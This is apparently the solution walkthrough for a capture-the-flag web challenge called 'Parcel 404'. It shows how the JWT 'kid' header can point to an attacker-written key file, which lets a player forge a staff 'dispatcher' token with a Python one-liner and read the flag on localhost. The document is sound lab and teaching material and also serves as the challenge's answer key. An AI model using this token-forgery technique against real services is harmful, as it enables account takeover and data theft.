# Parcel 404 Solution Walkthrough

This challenge is solved by abusing the JWT `kid` header. ByteExpress signs normal
customer tokens with `/app/keys/authentication/v1/customer.key`, but verification
takes the `kid` from the token and resolves it as a `.key` file path under
`/app/keys`. The carrier integration feature lets a customer write an
attacker-controlled signing secret to `/app/keys/integrations/<id>/<name>.key`, so
the player can point `kid` at that file, sign their own token, impersonate the
internal `dispatcher` account, and read the lost parcel manifest.

## Manual Path

### 1. Start From The Public Site

Open the challenge in a browser:

```text
http://localhost:5000
```

The home page shows example tracking numbers. One of them is:

```text
CYB-392
```

Track it from the homepage or visit:

```text
http://localhost:5000/track?id=CYB-392
```

The handling history says the parcel was handled by:

```text
dispatcher
```

That tells you `dispatcher` is a real internal identity worth investigating.

### 2. Find The Dispatch Console

Visit:

```text
http://localhost:5000/faq
```

The FAQ says parcels that cannot be automatically classified are worked from the
dispatch console, and that the console is linked from your account. Register and log
in (next step); the account page then shows an **Open dispatch console** link to:

```text
http://localhost:5000/staff
```

The console shell loads for any logged-in user, but its data endpoints
(`/api/dispatch/queues`, `/api/dispatch/parcels`, `/api/dispatch/manifests/<tracking>`)
require a staff account, so a normal customer token is not enough. The staff JS
(`/static/staff.js`) names those endpoints in a comment at the top.

### 3. Create A Customer Account

Register any normal account:

```text
http://localhost:5000/register
```

Example:

```text
Username: test
Password: password123
```

Then log in:

```text
http://localhost:5000/login
```

After login, the browser receives a cookie named:

```text
token
```

This cookie is a JWT.

### 4. Create A Carrier Integration

Go to your account page:

```text
http://localhost:5000/account
```

Click:

```text
Manage carrier integrations
```

Or directly visit:

```text
http://localhost:5000/settings/integrations
```

Create an integration with values you control. The webhook URL does not need to be
reachable.

```text
Name: test
Webhook URL: https://example.invalid/hook
Signing Secret: a
```

After creation, the page lists a **Signing Reference**. It will look like:

```text
integrations/1/test.key
```

The number may be different on your instance. Use the exact value your page shows.

The important relationship is:

```text
Signing Secret    = the key used to sign the forged JWT
Signing Reference = the value to put in the forged JWT header "kid"
```

### 5. Understand The JWT Trick

A normal customer JWT has a header like:

```json
{
  "alg": "HS256",
  "kid": "authentication/v1/customer.key",
  "typ": "JWT"
}
```

Notice the `kid` is a path to a `.key` file. The server loads exactly that file
(relative to its key directory `/app/keys`) to verify the token:

```text
/app/keys/authentication/v1/customer.key
```

The value is used verbatim -- it must resolve inside `/app/keys` and end in `.key`.
Carrier integration secrets are stored the same way:

```text
/app/keys/integrations/<id>/<name>.key
```

so a `kid` equal to your Signing Reference, e.g.:

```text
integrations/1/test.key
```

resolves to:

```text
/app/keys/integrations/1/test.key
```

which contains the Signing Secret you chose. You can now sign a token the server
will accept. (Point `kid` at a file that does not exist and the server tells you
`KID <path> not found`, confirming it resolves the `kid` as a key file path.)

### 6. Forge The Dispatcher Token

Header:

```json
{
  "alg": "HS256",
  "kid": "integrations/1/test.key",
  "typ": "JWT"
}
```

Payload:

```json
{
  "sub": "dispatcher",
  "aud": "byteexpress",
  "iat": 1786499121,
  "exp": 1990000000
}
```

The important claim is `sub: dispatcher`. Staff authorization looks up the database
account named by `sub` and checks its `is_staff` flag; the seeded `dispatcher`
account is staff, so the forged token becomes staff-authorized. There is no `role`
claim -- it is not used.

Sign with the exact Signing Secret from your integration (HS256, secret not base64
encoded). Common failure causes: wrong integration id/name in `kid`, secret
mismatch, `iat` in the future, `exp` already expired.

You can use https://jwt.io, or generate it locally:

```powershell
python -c "import jwt,time; print(jwt.encode({'sub':'dispatcher','aud':'byteexpress','iat':int(time.time())-60,'exp':1990000000}, 'a', algorithm='HS256', headers={'kid':'integrations/1/test.key','typ':'JWT'}))"
```

Replace `a` with your Signing Secret and `integrations/1/test.key` with your Signing
Reference.

### 7. Replace The Browser Cookie

In Chrome or Edge: DevTools -> Application -> Cookies -> `http://localhost:5000` ->
replace the value of the `token` cookie with the forged JWT -> Enter.

### 8. Access Dispatch Data

Reload:

```text
http://localhost:5000/staff
```

The console now loads the queue list from `/api/dispatch/queues` and shows every
queue with a parcel count, including one the routine dropdown never mentioned:

```text
lost (1)
```

Select it (or request it directly):

```text
http://localhost:5000/api/dispatch/parcels?status=lost
```

Response:

```json
[
  {
    "classification": "SEALED",
    "manifest": "/api/dispatch/manifests/CYB-404",
    "recipient": "CLASSIFIED",
    "sender": "CYBERBLITZ",
    "status": "lost",
    "tracking": "CYB-404"
  }
]
```

Follow the `manifest` URL:

```text
http://localhost:5000/api/dispatch/manifests/CYB-404
```

```json
{
  "classification": "SEALED",
  "contents": "CYBLTZ2026{example_flag}",
  "handled_by": null,
  "recipient": "CLASSIFIED",
  "sender": "CYBERBLITZ",
  "status": "lost",
  "tracking": "CYB-404"
}
```

The value of `contents` is the flag.

## Automated Solve

Start the challenge:

```powershell
docker compose up
```

In another terminal:

```powershell
python .\sol\solve.py http://localhost:5000
```

Expected output is the flag.

## What The Automated Script Does

1. Registers a random customer account.
2. Logs in and receives a normal customer JWT.
3. Creates a carrier integration with a random Signing Secret.
4. Reads the returned Signing Reference.
5. Signs a new JWT with `kid` set to that Signing Reference and `sub` set to `dispatcher`.
6. Replaces the session cookie with the forged token.
7. Requests `/api/dispatch/parcels?status=lost`.
8. Follows the returned manifest URL.
9. Prints the `contents` field as the flag.

## Changing The Standardized Flag

```text
src/database.py
```

Change:

```python
DEFAULT_FLAG = "CYBLTZ2026{example_flag}"
```

The seeded lost parcel `CYB-404` uses `DEFAULT_FLAG` (or the `FLAG` environment
variable when set), so no other source file needs to change.
